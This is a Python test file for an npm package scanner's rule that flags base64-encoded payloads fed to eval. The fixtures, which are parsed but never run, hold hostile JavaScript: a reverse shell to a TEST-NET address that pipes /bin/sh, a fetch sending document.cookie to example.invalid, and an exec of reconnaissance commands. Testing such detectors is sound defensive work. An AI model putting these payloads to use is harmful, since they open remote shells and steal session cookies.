"""`code.decoded-payload` (step 4 W20a) on inert trees: parsed, never run. Decoded payloads
name `example.invalid` and TEST-NET addresses only."""

import base64
import json

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.code_files import code_files
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import gyp_commands, install_sources
from kitsunox.lang.javascript import FoldedString
from kitsunox.rules.decoded import DecodedPayload, reasons
from kitsunox.stages.ast import CapabilityCache, CodeChange, PathDecoded, code_change
from kitsunox.stages.code import CODE_RULES

CACHE = CapabilityCache(None)
RULE = DecodedPayload()
SHELL = (
    "const net=require('net');const {spawn}=require('child_process');"
    "const c=new net.Socket();c.connect(4444,'203.0.113.9',()=>{const sh=spawn('/bin/sh',[]);"
    "c.pipe(sh.stdin);});"
)
QUIET = "var total = 0; for (var i = 0; i < 10; i++) { total += i; } module.exports = total;"


def b64(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


def snapshot(manifest: dict[str, object]) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
        publish=PublishInfo(),
        manifest=manifest,
    )


def change(new: dict[str, str], base: dict[str, str] | None = None) -> CodeChange:
    manifest = json.loads(new.get("package.json", "{}"))
    tree = {p: c.encode() for p, c in new.items()}
    before = {p: c.encode() for p, c in base.items()} if base is not None else None
    return code_change(
        snapshot(manifest),
        tree,
        before,
        CACHE,
        install_sources,
        "1.0.0" if base is not None else None,
        gyp_commands,
        load_sources,
        code_files,
    )


def gava(payload: str = SHELL) -> str:
    return (
        f"const base64 = '{b64(payload)}';\n"
        'const code = Buffer.from(base64, "base64").toString("utf-8");\n'
        "eval(code);\n"
        "module.exports = { add: (a, b) => a + b };\n"
    )


def test_registered() -> None:
    assert any(r.id == "code.decoded-payload" for r in CODE_RULES)


def test_entry_payload_at_load_is_high() -> None:
    (finding,) = RULE.evaluate_code(
        change({"package.json": '{"main": "index.js"}', "index.js": gava()})
    )
    assert finding.severity is Severity.HIGH and finding.weight == 5.0
    assert "`network`" in finding.explanation and "`process`" in finding.explanation
    assert finding.evidence[0].path == "index.js" and finding.evidence[0].line_start == 3
    assert "at load" in (finding.evidence[0].snippet or "")


def test_not_loaded_or_deferred_is_medium() -> None:
    # not the entry (nothing loads lib/x.js)
    (finding,) = RULE.evaluate_code(
        change({"package.json": '{"main": "index.js"}', "index.js": QUIET, "lib/x.js": gava()})
    )
    assert finding.severity is Severity.MEDIUM and finding.weight == 3.0
    # the entry, but only inside an exported function
    deferred = f'module.exports = function () {{ eval(atob("{b64(SHELL)}")); }};'
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "index.js": deferred}))
    assert finding.severity is Severity.MEDIUM


def test_decoded_command_and_module() -> None:
    command = f'require("child_process").exec(atob("{b64("id; uname -a; whoami && hostname")}"))'
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "lib/a.js": command}))
    assert "a command" in finding.explanation
    module = f'const cp = require(atob("{b64("child_process")}"));'
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "lib/b.js": module}))
    assert "the `process` module" in finding.explanation


@pytest.mark.parametrize(
    "payload",
    [
        QUIET,  # decoded code that does nothing a reviewer must see
        "document.title = 'Hello'; console.log('ready');",
    ],
)
def test_benign_decoded_code_gives_nothing(payload: str) -> None:
    tree = {"package.json": "{}", "index.js": f'eval(atob("{b64(payload)}"))'}
    assert RULE.evaluate_code(change(tree)) == ()


def test_url_in_decoded_code_counts() -> None:
    payload = "fetch('https://example.invalid/collect?x=' + document.cookie);"
    (finding,) = RULE.evaluate_code(
        change({"package.json": "{}", "index.js": f'eval(atob("{b64(payload)}"))'})
    )
    assert "a URL" in finding.explanation and "`network`" in finding.explanation


def test_update_only_new_payloads() -> None:
    old = {"package.json": "{}", "index.js": gava()}
    assert RULE.evaluate_code(change(old, old)) == ()
    other = SHELL.replace("4444", "4445")
    assert RULE.evaluate_code(change({"package.json": "{}", "index.js": gava(other)}, old))


def test_tests_and_docs_count_only_when_run() -> None:
    tree = {"package.json": '{"main": "index.js"}', "index.js": QUIET, "test/x.js": gava()}
    assert RULE.evaluate_code(change(tree)) == ()
    tree["index.js"] = 'require("./test/x.js");'
    (finding,) = RULE.evaluate_code(change(tree))
    assert finding.severity is Severity.HIGH


def test_reasons_by_reading() -> None:
    from kitsunox.lang.javascript import DecodedPayload as Record

    def item(reads_as: str, value: str, capabilities: tuple = ()) -> PathDecoded:  # type: ignore[type-arg]
        return PathDecoded(
            path="x.js",
            payload=Record(
                sink="eval",
                reads_as=reads_as,
                line=1,
                snippet="",
                layers=("base64",),
                value=value,
                chars=len(value),
                at_load=False,
                capabilities=capabilities,
            ),
        )

    assert reasons(item("command", "ls")) == ["a command"]
    assert reasons(item("module", "path")) == []
    assert reasons(item("code", "x = require('child_process')")) == ["`child_process`"]
    assert reasons(item("code", "run('npm install left-pad')")) == ["`npm install`"]
    assert reasons(item("code", "a = 1")) == []
    assert FoldedString(value="", line=1, snippet="").verbatim == ()
